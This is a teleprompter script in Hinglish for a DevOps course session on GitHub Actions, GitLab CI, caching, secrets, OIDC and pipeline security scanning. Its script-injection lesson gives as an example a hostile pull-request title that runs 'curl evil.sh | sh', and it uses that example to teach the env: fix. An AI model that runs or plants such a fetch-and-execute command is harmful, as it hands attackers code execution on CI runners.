# 🎙️ 02a: TELEPROMPTER / READ-ALOUD SCRIPT: SESSION-20_github-actions-and-devsecops

*Extracted word-for-word from `02_script.md` by `tools/teleprompter/extract.py` (voiceover prose only; [VISUAL] directives, code fences and metadata removed; markdown stripped). If you edit spoken text, edit the script first, then re-run extraction. `teleprompter/` videos are built from this file.*

**Spoken words:** ~3,725 · **Episodes:** 4

---

# EPISODE 1: GitHub Actions

## Foreman ke Bina Conveyor (sirf kahaani)

Jenkins mein humne ek foreman hire kiya, uska daftar chalaya, uske attachments, backup aur workbenches sambhaale. Ab ek doosra tareeka: conveyor seedha vault ke andar hi bani hai. Conveyor ki sheet ek khaas folder mein, blueprint ke bagal mein. Kuch ghatnaayein conveyor ko jagaati hain: naya revision, review request, ek button, ya timetable. Stations saath saath chalte hain, aur har station ke andar kadam ek ke baad ek. Har station ke liye vault ek taazi, khaali workbench deta hai, aur kaam ke baad use hata deta hai; foreman ka daftar sambhalne ki zaroorat nahi. Chahein to team apni workbench bhi laga sakti hai, back hall mein, jo khud vault ko phone karke kaam leti hai. Par khule vault par aisi workbench kabhi nahi, kyunki koi bhi baahar wala apna kaam us par chala sakta hai. Bagal mein ek doosri company ka vault bhi hai, jisme apni conveyor hai, bas sheet ka naam aur shabd alag. Aur kabhi kabhi station bahar se ek aujaar udhaar leta hai. Us aujaar ko "jo kal tak mila" kehkar mat bulao; version se bulana theek hai, serial number se sabse surakshit. Ab asli naam.

## Ab Asli Naam: Workflow, Event, Job, Step, Runner

Vault ke andar ki conveyor hai GitHub Actions, aur sheet hai .github/workflows/ mein ek workflow file. Jagaane wali ghatna hai event, jo on: mein likhte hain. Saath saath stations hain jobs, aur kadam hain steps. Vault ki taazi workbench hai GitHub-hosted runner, aur apni workbench self-hosted runner. Doosra vault hai GitLab. Udhaar aujaar hai uses: wala action, aur serial number hai poora commit SHA.

## Workflow ke Hisse

GitHub Actions mein CI repo ke andar hi hai. Workflow ek YAML file hai. on batata hai kaun sa event workflow chalayega: push, pull_request, workflow_dispatch jo button se chalta hai, ya schedule jo cron ki tarah chalta hai, aur UTC mein. jobs mein kaam hote hain, aur ye default mein ek saath chalte hain. Har job ke paas runs-on hota hai, yaani kaun sa runner, jaise ubuntu-latest, ek bilkul saaf VM jo job ke baad hata di jaati hai. Job ke andar steps ek ke baad ek: ya run se shell command, ya uses se koi taiyaar action, jaise actions/checkout. Jenkins se tulna: Jenkinsfile ki jagah workflow, stage ki jagah job, aur agent ki jagah runner. Chhote aur medium projects ke liye ye bahut sahulat wala hai, kyunki Jenkins server sambhalna nahi padta.

## Pehla Workflow

Ek chhoti Python service ki CI:

Push karte hi Actions tab mein run dikhta hai, har step ke log ke saath. Test fail ho to pull request par laal cross aata hai, aur wahi Session 19 jaisa required check ban sakta hai. Ek aur cheez: step ka exit code non-zero ho to job fail. Ye wahi Session 6 ka sabak hai, jo har CI tool ke neeche chalta hai.

## Runner: Hosted aur Self-hosted

Runner do tarah ke hote hain. GitHub-hosted: har job ke liye ek naya saaf VM, jise GitHub chalata hai, aur uske minutes ka hisaab plan ke saath badalta hai, isliye live billing page dekho. Self-hosted: aapki apni machine, jaise Session 19 ka private subnet wala agent, jo bahar ki taraf GitHub se judti hai. Ye tab kaam aata hai jab job ko aapke private network tak pahunchna ho, ya khaas hardware chahiye. Par ek chetavni: self-hosted runner ko public repo par kabhi mat chalao. Koi bhi pull request ka code us runner par chal sakta hai, aur wahan se aapke network tak raasta hai.

## GitLab CI

Har team GitHub par nahi hoti. GitLab ek aur Git platform hai jisme CI pehle se andar hai, aur uski file ka naam .gitlab-ci.yml hai, repo ki jad mein. Vichar wahi, alfaaz alag. Pehle stages ki list: build, test, deploy. Ek stage ke jobs saath chalte hain, aur stages ek ke baad ek. Har job mein image, yaani kis container image ke andar chalega, aur script, yaani commands ki list. GitHub ke on: ki jagah rules: tay karta hai ki job kab banega, jaise sirf default branch par. needs se job stage ka intezaar kiye bina shuru ho sakta hai. Artifacts aur cache ke wahi do idea. GitLab mein bhi use runner kehte hain, aur tags se tay hota hai ki kaunsa runner kaam uthaye. Wahi dhyaan: apna runner public repo par mat lagao. Ek bonus: pages naam ki job public folder ko GitLab Pages par website bana deti hai. Aap kisi bhi platform par ho, pin karna, secrets ko masked variables mein rakhna, aur chhoti pipeline, ye sab sikha hua kaam aata hai. Lab: apni ci.yml ko kaagaz par .gitlab-ci.yml mein likho, aur dekho kaunsa hissa seedha mil jaata hai.

## Action ko Pin Karo

uses: mein aap kisi aur ka code apne workflow mein bula rahe ho. Isliye usse bharose se bulao. Branch ka naam, jaise @main, kabhi nahi: wo kal kuch bhi ho sakta hai. Tag, jaise @v7, theek hai bharose ke publishers ke liye. Version number badalte rehte hain: jo hum likhte hain wo November 2026 ke hain, aur actions ka releases page dekh kar apna version chuno. Sabse surakshit: poora commit SHA, jaise @3f2a..., jo badal nahi sakta. Tab updates ko haath se mat dhoondho: Dependabot actions ke updates ke pull request khud bana deta hai, jisme SHA aur version dono likhe hote hain. Reviewer un pull requests ko review karke merge karta hai. Aur ek aur niyam: third-party action jo aapke secrets dekhti ho, use pehle padh lo.

## Lab: Apna Workflow Banao

Lab. Ek chhota repo banao jisme app.py mein ek function ho, jaise nights(check_in, check_out), aur test_app.py mein pytest ke do tests. .github/workflows/ci.yml mein upar wala workflow rakho, aur push karo. Actions tab mein run kholo aur har step ka log dekho. Ab ek test jaan boojh kar tod do, ek branch par, aur pull request kholo. Check laal hoga. Phir branch protection mein ye check required karo, jaise Session 19 mein Jenkins ka check tha, aur dekho ki merge ka button grey ho jaata hai. Test theek karo aur check hara. Ab aapka CI repo ke andar hi rehta hai, aur uske badlaav bhi pull request se hote hain.

Is session ka ticket, ATITHI-020. Mrs. Mehta kehti hain: "Koi bhi badlaav bina jaanch ke andar na jaye, aur koi galti se password code mein na daal de." Done when: har push par test aur security check chale, fail hone par merge ruk jaye, production deploy ek insaan ke approve karne tak rukkar rahe, aur secret wala commit hook mana kare. Ant mein handover note likhna aur saaf likhna ki self-hosted runner abhi test nahi hue.

## Recap aur Bridge

Recap: workflow, job aur step, runner ke do tareeke, aur action ko pin karna. Ab workflow ko tez aur samajhdar banate hain. Kahaani mein agla kadam: kal ke saamaan ki shelf, aur har combination par wahi jaanch.

---

# EPISODE 2: Tez aur Samajhdar

## Barah Minute ki Conveyor, Roz Chaalis Baar (sirf kahaani)

Atithi ki conveyor barah minute leti hai, aur din mein chaalis baar chalti hai. Team ka bahut samay intezaar mein jaata hai, aur designer us beech doosra kaam shuru kar deta hai. Har run mein chaar minute sirf saamaan laane mein. Isliye kal ka saamaan ek shelf par rakha jaata hai, aur shelf par saamaan ki soochi ki ungli ki chhaap. Soochi nahi badli, to saamaan shelf se. Phir, Atithi ki service alag alag halls mein alag tool versions par chalti hai, to wahi jaanch har combination par, saath saath. Do revisions ek minute ke andar aaye, to purani run band. Ek station apna natija ek tray mein rakh kar agle station ko deta hai, aur wo agla station sirf master par chalta hai. Session 18 ka standard manual yahan bhi hai: ek saanjhi conveyor sheet, jise baaki sheets edition ke naam se bulati hain. Aur conveyor sirf naye revision par nahi jaagti: timetable raat ko ek jaanch chalata hai, aur deewar par ek button bhi hai. Ab asli naam.

## Ab Asli Naam: Cache, Matrix, Concurrency, Artifacts

Kal ke saamaan ki shelf hai cache, aur ungli ki chhaap hai cache key. Har combination par jaanch hai matrix. Purani run band karna hai concurrency. Tray hai artifact, aur agla station needs se intezaar karta hai. Saanjhi sheet hai reusable workflow. Timetable hai schedule, aur button hai workflow_dispatch.

## Cache: Kal ki Mehnat Aaj Kaam Aaye

Agar workflow barah minute leta hai aur din mein chaalis baar chalta hai, to cache, matrix aur concurrency bahut farq daalte hain. Cache mein dependencies ko ek baar download karke save kar lete hain, aur agli run mein wahi se utha lete hain. Key ek hash hoti hai, jaise requirements.txt ki, hashFiles('requirements.txt'). Jab tak file nahi badli, key wahi, aur cache wapas mil jaata hai. File badli to nayi key aur naya download. Aasaan tareeka: actions/setup-python mein cache: pip likh do, to ye sab apne aap hota hai. Ek chetavni: cache sirf speed ke liye hai, sahi result ke liye nahi. Workflow cache ke bina bhi chalna chahiye, bas dheema.

## Matrix: Ek Job, Kai Combination

Matrix ek job ko kai combinations par chalata hai. Do operating systems aur teen Python versions, to chhe jobs ek saath. Isse compatibility ek saath pakdi jaati hai: Atithi ki service server par 3.12 par chalegi, par developer ke laptop par 3.11 ho sakta hai. fail-fast ka matlab ek job fail hone par baaki rok do. include aur exclude se kuch combination jodna ya hatana hota hai. Ek ghar ki baat: chhe jobs ka matlab chhe guna minutes ka hisaab, isliye matrix wahi rakho jo sach mein chahiye. Session 18 ke parallel stages ka yahi bada roop hai.

## Concurrency aur Artifacts

Do baar jaldi jaldi push karne par pehli run bekaar hai. concurrency ke group aur cancel-in-progress: true se purani run apne aap cancel ho jaati hai. Ye Jenkins ke disableConcurrentBuilds ka dusra roop hai. Ek job ka natija doosre job ko dena ho, to artifacts: upload-artifact se build job ka output save karo, aur needs: build ke saath deploy job mein download-artifact. if: github.ref == 'refs/heads/main' se deploy sirf main par. Version 4 ke artifacts ke naam har run mein alag hone chahiye, isliye matrix mein naam mein combination jodo. Aur artifacts ki ek retention period hoti hai, jisse storage ka kharcha bachta hai.

## Reusable Workflow

Session 18 mein humne dus services ke liye Jenkins shared library dekhi thi. Actions mein iska roop reusable workflow hai. Ek shared repo mein ek workflow on: workflow_call ke saath likhte ho, jo inputs leta hai, jaise Python version. Aur har service ka workflow sirf chaar line mein use bulata hai: uses: atithi/atithi-workflows/.github/workflows/python-ci.yml@v1. Wahi niyam: version tag lagao, @v1, taaki ek badlaav sab ko ek saath na tode, aur use bhi pull request se review karo. Is tarah nayi service ka workflow chhota rehta hai aur standard sab jagah ek jaisa.

## Schedule aur Manual Run

Workflow sirf push par nahi chalta. schedule ke saath cron: '30 20 * * *' roz ek tay samay par chalta hai, jaise raat ka dependency scan, kyunki kal tak jo package theek tha, aaj uski nayi kamzori mil sakti hai. Dhyaan: ye cron UTC mein hai, to 20:30 UTC Bharat mein raat ke do bajte hain. Aur workflow_dispatch ek button hai: Actions tab mein "Run workflow" dabao, aur inputs chuno, jaise environment. Isse haath se deploy ya re-run bina nayi commit ke. Ek niyam: schedule sirf default branch ke workflow se chalta hai.

## Lab: Matrix, Cache aur Artifact

Lab. Pichhle workflow mein strategy: matrix: python: ['3.11','3.12'] jodo, aur python-version: {{ matrix.python }}. setup-python mein cache: pip likho. Ek step mein pytest --junitxml=report.xml, aur upload-artifact mein name: report-{{ matrix.python }}. Ab concurrency ka block bhi jodo. Do baar push karo. Doosri baar log mein "Cache restored" dikhega aur run tez hogi. Ek aur test: jaldi jaldi do push karo aur dekho ki pehli run cancel ho gayi. Aakhir mein run page se artifacts download karke dekho.

## Recap aur Bridge

Recap: cache, matrix, concurrency, artifacts aur reusable workflow. Ab deploy ke liye secrets, aur bina stored key ke AWS tak pahunchne ka tareeka. Kahaani mein agla kadam: vault ki key cabinet, "haan" wala darwaza, aur badge desk ke liye taazi chitthi.

---

# EPISODE 3: Secrets aur OIDC

## Lambi Chaabi ka Bojh (sirf kahaani)

Conveyor ko landlord ke office mein kaam karna hai. Ek tareeka: office ki chaabi vault ki key cabinet mein rakho. Par wo lambi chaabi hai: jab tak koi badle nahi, chalti rehti hai, aur leak ho sakti hai. Vault ek suraksha deta hai: baahar ki copy se aayi review request ko cabinet milti hi nahi. Production ka ek alag darwaza hai: ek tay insaan ki "haan" ke bina station aage nahi jaata, aur us darwaze ki apni drawer hai, jo sirf usi station ko milti hai. Ek chaalaak khatra bhi hai. Kisi ne review request ke title mein hi ek hukm likh diya, aur station ne title ko seedha apne nirdesh mein padh kar wo hukm maan liya. Surakshit tareeka: title pehle ek label wale lifafe mein, aur phir sirf text ki tarah padho. Aur sabse achha: chaabi ho hi nahi. Workbench vault se ek taazi, signed chitthi maangti hai: "main rooms project ki master conveyor hoon". Wo chitthi landlord ki badge desk par dikhati hai. Desk apna niyam dekhti hai, kaun sa project aur kaun sa draft allowed hai, aur kuch minute ke liye ek duty badge de deti hai. Aur agar kabhi chaabi galti se blueprint mein likh di gayi, to pehle chaabi band, phir logbook, phir book se hatana, aur phir pehra. Ab asli naam.

## Ab Asli Naam: Secrets, Environments, Script Injection, OIDC

Vault ki key cabinet hai GitHub Actions secrets, aur fork se aaye pull requests ko secrets nahi milte. Production ka darwaza hai environment, required reviewers ke saath. Title ka hukm ban jaana hai script injection, aur lifafa hai env:. Taazi chitthi hai OIDC token, badge desk hai AWS STS, uska niyam hai role ki trust policy, aur kuch minute ka badge hai temporary credentials.

## Secrets, Environments aur Token ki Ijaazat

AWS ki access key ko GitHub secrets mein rakhna sahi shuruaat hai, par wo long-lived key hai, Session 9 ka wahi sabak. Pehle secrets ka sahi tareeka, phir OIDC. Secrets repository ya environment level par rakhte hain, aur workflow mein ${{ secrets.NAME }} se use karte hain. Log mein GitHub unhe mask karta hai, par Session 19 ki baat yaad rakho: masking ek parda hai, taala nahi. Fork se aane wale pull requests ko secrets nahi milte, jo achha safety feature hai. production jaise environment mein required reviewers lag sakte hain, jisse deploy tabhi chalta hai jab koi insaan haan kahe, aur environment ke secrets sirf us job ko milte hain. Ye suvidha plan par nirbhar hai, isliye dekh lo. Aur workflow ke GITHUB_TOKEN ki ijaazat permissions: block se kam rakho, jaise contents: read, taaki bhool se bhi wo zyada na kar sake.

## Script Injection: Title Mein Command

Ek bahut aam galti. Workflow mein run: echo "{{ github.event.pull_request.title }}" likha hai. {{ }} ke andar ki cheez shell chalne se pehle text mein bhar di jaati hai. Agar koi pull request ka title likhe fix"; curl evil.sh | sh; ", to wo title command ban jaata hai aur aapke runner par chal jaata hai. Ye script injection hai, aur Session 17 ke double quotes ke jaal ka bada bhai. Hal: bahar ke text ko pehle env: mein daalo, aur shell mein "$TITLE" ki tarah use karo, jahan shell use sirf data maanta hai. Aur pull_request_target jaise events se bacho, kyunki wo base repo ke secrets ke saath bahar ka code chala sakte hain.

## OIDC: IAM Role Bina Stored Key ke

OIDC mein runner GitHub se ek chhota identity token maangta hai, use AWS STS ke saamne rakhta hai, aur STS dekhta hai ki role ki trust policy ke hisaab se ye repo aur branch ya environment allowed hai ya nahi. Allowed ho to chhota, kuch minute ka credential milta hai, jaise Session 9 ke assume-role mein tha. Koi key GitHub mein hai hi nahi. Workflow mein permissions: id-token: write aur aws-actions/configure-aws-credentials ke saath role-to-assume. AWS mein ek identity provider token.actions.githubusercontent.com banta hai, aur role ki trust policy mein sub ki shart likhte hain, jaise repo:atithi/rooms-service:ref:refs/heads/main. Dhyaan: GitHub ke naye repos mein sub ke andar owner aur repo ke ID bhi jude hote hain, jaise repo:atithi@123/rooms-service@456:ref:refs/heads/main. Isliye pehle ek chhote debug step se apne run ka asli sub dekho, aur wahi trust policy mein likho, warna AWS Not authorized kahega. Ye shart zaroori hai: bina iske koi bhi repo wo role le sakta hai.

## Secret Leak Ho Gaya: Pehle Kya

Kisi ne galti se key commit kar di. Session 9 ka kram yahan bhi wahi: pehle key band karo, history baad mein. Ek, us key ko turant revoke ya deactivate karo, kyunki jab tak wo push hui, usse ek bot padh chuka ho sakta hai. Do, CloudTrail jaise logs se dekho ki us key se kuch hua ya nahi. Teen, tab history se hatao, git filter-repo ya BFG jaise tool se, aur team ko bolo ki sab dobara clone karein. Chaar, aage ke liye pehra: GitHub ka secret scanning aur push protection, aur ek pre-commit hook jo commit se pehle hi key pakad le. Seedha sabak: history saaf karne se key wapas safe nahi hoti. Safe tab hoti hai jab wo band ho.

## Lab: Secret, Environment aur Approval

Lab. Repo mein ek secret DEMO_TOKEN banao. Workflow mein env: DEMO_TOKEN: {{ secrets.DEMO_TOKEN }} aur run: echo "length={#DEMO_TOKEN}". Phir ek environment production banao aur khud ko required reviewer rakho. deploy job mein environment: production likho. Run karo: job approval par rukega, aur haan dene ke baad hi chalega. Ek aur step jodo jo pull request ka title env: ke raaste padhe, aur "$TITLE" ki tarah echo kare. Agar aapke paas AWS account hai, to ek OIDC provider aur ek role banao jiski trust policy mein sirf aapka repo ho, aur aws sts get-caller-identity --query UserId --output text chala kar dekho (poora output mat chhapo: usme account number aata hai, aur public repo ke logs sabko dikhte hain). Lab ke baad role aur provider hata do.

## Recap aur Bridge

Recap: secrets, token ki ijaazat, script injection aur OIDC. Ab pipeline mein security checks: DevSecOps. Kahaani mein agla kadam: conveyor ke har station par inspection, blueprint inspector se stall design ke X-ray tak.

---

# EPISODE 4: Pipeline mein Security

## Inspection Aakhir mein Kyun? (sirf kahaani)

Pehle Atithi mein suraksha ka ek hi afsar tha, jo opening se bilkul pehle aata tha. Ek badi kami mili, to hafton ki deri, aur sab ek doosre se naraaz. Ab inspection conveyor ke har padaav par hai, chhoti chhoti, shuru se. Paanch jaanch. Ek: kahin blueprint mein koi chaabi to nahi likh di. Do: blueprint inspector, jo hamari apni drawings mein jaane maane galat pattern dhoondhta hai. Teen: suppliers se aaye parts ki recall list. Chaar: finished stall design ka X-ray. Paanch: halls book karne wale master plan ki jaanch. Aur sabse pehle, designer ki apni desk par ek jaanch, book mein likhne se pehle. Wo jaanch designer chhod sakta hai, conveyor ki jaanch koi nahi chhod sakta. Aur har cheez par conveyor rokoge, to log alarm sunna band kar denge. Isliye sirf gambhir aur theek ho sakne wali kami par rokna, baaki ko board par: abhi theek karo, risk maana kaaran aur aakhri tareekh ke saath, ya galat alarm. Ab asli naam.

## Ab Asli Naam: DevSecOps, SAST, SCA, Image Scan

Har padaav par inspection hai DevSecOps, ya shift left. Chaabi ki jaanch hai secrets scanning. Blueprint inspector hai SAST, supplier recall list hai dependency scanning yaani SCA, stall design ka X-ray hai container image scanning, aur master plan ki jaanch hai IaC scanning. Designer ki desk ki jaanch hai pre-commit hook, aur na chhodi ja sakne wali jaanch hai required check.

## Security Aakhir mein Kyun Nahi

Purane tareeke mein security team release ke bilkul aakhir mein aati thi. Ek bada issue mila to hafton ki deri. DevSecOps ka matlab hai ki security pipeline ke har stage par chhote automatic checks ban kar rahe, shuru se. Isse "shift left" kehte hain: problem jitni jaldi pakdi, utni sasti. Aur ek aur faayda: developer ko jawab turant milta hai, usi pull request mein, jab wo kaam abhi uske dimaag mein hai.

## Security Checks ki Parten

Paanch parten yaad rakho. Ek: secrets scan, jaise Gitleaks, jo dekhta hai ki kisi ne key ya token commit to nahi kiya. Do: SAST, jaise CodeQL ya SonarQube, jo hamare apne code mein galat pattern dhoondhta hai, jaise SQL injection. Teen: dependency scan, yaani SCA, jaise pip-audit aur Dependabot, jo bahar ke packages ki known kamzoriyan dhoondhta hai. Chaar: image scan, jaise Trivy, jo Docker image ke andar ke packages jaanchta hai. Paanch: infrastructure code ka scan, jaise Terraform ke liye Checkov, jo hum aage dekhenge. Har tool alag cheez pakadta hai, aur koi ek tool sab kuch nahi karta.

## Pehla Gate: Commit se Pehle

Sabse sasta gate commit se pehle hai. Session 16 ka pre-commit hook yaad hai? Ek hook jo staged files par secrets scan chalaye, jaise gitleaks protect --staged, ya naye version ka gitleaks git --staged, aur secret mile to commit hone hi na de. Ye pehla gate hai, kyunki key commit hone se pehle hi rok li jaati hai, aur history mein kabhi jaati hi nahi. Par hook developer ke apne laptop par hai aur use skip kiya ja sakta hai, --no-verify se. Isliye pipeline dusra gate hai, jise koi skip nahi kar sakta. Dono chahiye: ek jaldi ke liye, ek bharose ke liye.

## Gate Sochkar Lagao: Shor Nahi, Signal

Har finding par build fail karoge, to pipeline roz tootegi, aur team use ignore karna seekh legi. Wahi shor wali baat jo Session 15 ke alarm mein thi. Isliye gate sochkar lagao. CRITICAL aur HIGH, jinka fix available hai, un par build fail. Baaki ko report karo aur plan karo. Kuch findings false positive hongi, aur kuch par risk accept karna padega, par uska karan aur samay-seema likhni chahiye, jaise .trivyignore mein comment ke saath. Aur ek aur niyam: security job ko required check banao, warna wo sirf suggestion rehta hai. Aur dependencies ke updates Dependabot khud pull request mein bhej deta hai, to naye version tak pahunchna roz ka chhota kaam rahe, saal ka bada nahi.

## Lab: Security Job

Lab. Workflow mein ek security job jodo. Secrets scan ke liye Gitleaks ka official action. Dependencies ke liye pip install pip-audit && pip-audit -r requirements.txt. Aur Trivy ka filesystem scan: trivy fs --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 .. Ab requirements.txt mein jaan boojh kar ek purana, jaana-maana vulnerable package version rakho, aur dekho ki job fail hoti hai. Report padho: package, kamzori ka ID, aur kis version mein fix hai. Version upgrade karo aur job pass karao. Phir ek pre-commit hook lagao jo gitleaks se staged files dekhe, aur ek nakli key likh kar commit karne ki koshish karo: hook use rok dega. Naye tool versions ke liye unki official docs dekhna.

## Recap aur Bridge

Recap: Git, Jenkins, GitHub Actions aur security gates. Pipeline ab security checks ke saath chalti hai. Par abhi tak pipeline jo artifact banati hai, wo ek jar ya zip file hai, jise chalane ke liye har server par sahi Java ya Python version chahiye. Ab hum use ek container image mein pack karenge, jo har server par ek jaisa chalega, aur "mere laptop par to chal raha tha" wali baat hamesha ke liye khatam. Agla session: Docker. Kahaani mein agla kadam: event ke andar stall, aur stall design.
